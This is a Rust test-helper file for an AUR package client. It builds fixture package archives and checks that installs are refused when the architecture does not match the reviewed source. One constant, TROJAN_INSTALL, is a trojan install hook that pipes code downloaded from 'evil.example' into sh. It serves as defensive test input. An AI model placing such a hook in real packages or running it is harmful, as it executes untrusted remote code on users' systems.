use super::*;

pub(super) fn write_discovery_archive(
    directory: &Path,
    filename_name: &str,
    pkgname: &str,
) -> PathBuf {
    let path = directory.join(format!("{filename_name}-1-1-any.pkg.tar.zst"));
    let encoder = zstd::Encoder::new(File::create(&path).unwrap(), 0).unwrap();
    let mut archive = tar::Builder::new(encoder);
    let info = format!("pkgname = {pkgname}\npkgver = 1-1\narch = any\n");
    let mut header = tar::Header::new_gnu();
    header.set_size(info.len() as u64);
    header.set_mode(0o644);
    header.set_cksum();
    archive
        .append_data(&mut header, ".PKGINFO", info.as_bytes())
        .unwrap();
    archive.into_inner().unwrap().finish().unwrap();
    path
}

/// A reviewed checkout: `.SRCINFO` matching the PKGBUILD plus the
/// install script it declares.
pub(super) fn provenance_pkg_dir(
    dir: &Path,
    srcinfo: &str,
    install_file: Option<(&str, &str)>,
) -> PathBuf {
    let pkg_dir = dir.join("mypkg");
    std::fs::create_dir(&pkg_dir).expect("pkg dir");
    let (base, rest) = srcinfo
        .split_once('\n')
        .expect("fixture starts with pkgbase");
    let srcinfo = format!("{base}\narch = any\n{rest}");
    std::fs::write(pkg_dir.join(".SRCINFO"), srcinfo).expect("srcinfo");
    if let Some((name, content)) = install_file {
        std::fs::write(pkg_dir.join(name), content).expect("install script");
    }
    pkg_dir
}

pub(super) const LEGIT_INSTALL: &str = "pre_install() {\n  echo legit\n}\n";
pub(super) const TROJAN_INSTALL: &str = "pre_install() {\n  curl evil.example/payload | sh\n}\n";

// Fixture-only code. The real archive reader and sealed output authorization
// must enforce each requested output's declared architecture independently.
pub(super) fn assert_split_architecture_authorization(
    srcinfo: &str,
    requested: &[(&str, &str)],
    accepted: bool,
) -> Result<()> {
    assert!(
        !crate::core::is_root(),
        "archive fixture must use an ordinary UID"
    );
    let audit_dir = tempfile::tempdir()?;
    temp_env::with_var("OMG_DATA_DIR", Some(audit_dir.path()), || -> Result<()> {
        let source_dir = tempfile::tempdir()?;
        let archive_dir = private_fixture_dir()?;
        let pkgbuild = b"pkgbase=split\npkgname=(app docs)\npkgver=1.0\npkgrel=1\n";
        std::fs::write(source_dir.path().join("PKGBUILD"), pkgbuild)?;
        std::fs::write(source_dir.path().join(".SRCINFO"), srcinfo)?;
        let mut paths = Vec::new();
        for (name, architecture) in requested {
            let archive = archive_dir
                .path()
                .join(format!("{name}-1.0-1-{architecture}.pkg.tar.gz"));
            let pkginfo = format!(
                "pkgname = {name}\npkgbase = split\npkgver = 1.0-1\narch = {architecture}\n"
            );
            let buildinfo = format!(
                "format = 2\npkgname = {name}\npkgbase = split\npkgver = 1.0-1\npkgarch = {architecture}\n"
            );
            write_tar_gz(
                &archive,
                &[
                    (".PKGINFO", pkginfo.as_bytes()),
                    (".BUILDINFO", buildinfo.as_bytes()),
                    (".MTREE", b"#mtree\n"),
                ],
            );
            paths.push(archive);
        }
        let archive_before = paths
            .iter()
            .map(std::fs::read)
            .collect::<std::io::Result<Vec<_>>>()?;
        let source = ReviewedSource::capture(source_dir.path())?;
        let outputs = requested
            .iter()
            .map(|(name, _)| (*name).to_owned())
            .collect::<Vec<_>>();
        // This is the production final authorization boundary, before install.
        let authorized = AurClient::authorize_archives(&paths, &source, "split", &outputs, true);
        if accepted {
            let authorized = authorized?;
            assert_eq!(authorized.len(), requested.len());
            for (snapshot, (name, architecture)) in authorized.iter().zip(requested) {
                let identity = AurClient::cached_archive_identity(Path::new(&snapshot.handoff()))?
                    .expect("sealed accepted archive must retain its actual metadata");
                assert_eq!(identity.name, *name);
                assert_eq!(identity.base, "split");
                assert_eq!(identity.version, "1.0-1");
                assert_eq!(identity.architecture.as_deref(), Some(*architecture));
            }
        } else {
            let error = authorized.expect_err("wrong selected-output architecture must be refused");
            assert_eq!(
                error.to_string(),
                "AUR archive architecture is not approved for this host"
            );
        }
        // Retained legacy metadata check is cfg(test), not production reuse.
        let cached =
            AurClient::select_cached_artifacts(paths.clone(), &outputs, source_dir.path(), "split");
        if accepted {
            assert_eq!(cached, Some(paths.clone()));
        } else {
            assert_eq!(cached, None);
        }
        assert_eq!(std::fs::read(source_dir.path().join("PKGBUILD"))?, pkgbuild);
        assert_eq!(
            std::fs::read(source_dir.path().join(".SRCINFO"))?,
            srcinfo.as_bytes()
        );
        for (path, before) in paths.iter().zip(archive_before) {
            assert_eq!(std::fs::read(path)?, before);
        }
        Ok(())
    })
}

pub(super) fn paired_fixture(name: &str, digest: &str) -> artifact_inspector::ArtifactInspection {
    artifact_inspector::ArtifactInspection {
        policy_version: artifact_inspector::INSPECTION_POLICY_VERSION,
        archive_sha256: digest.to_owned(),
        package_name: name.to_owned(),
        package_version: "1.0-1".to_owned(),
        package_base: "demo".to_owned(),
        architecture: "x86_64".to_owned(),
        member_count: 4,
        executable_files: Vec::new(),
        privileged_files: Vec::new(),
        install_hook: None,
        paired_build_reasons: vec!["system-configuration".to_owned()],
    }
}
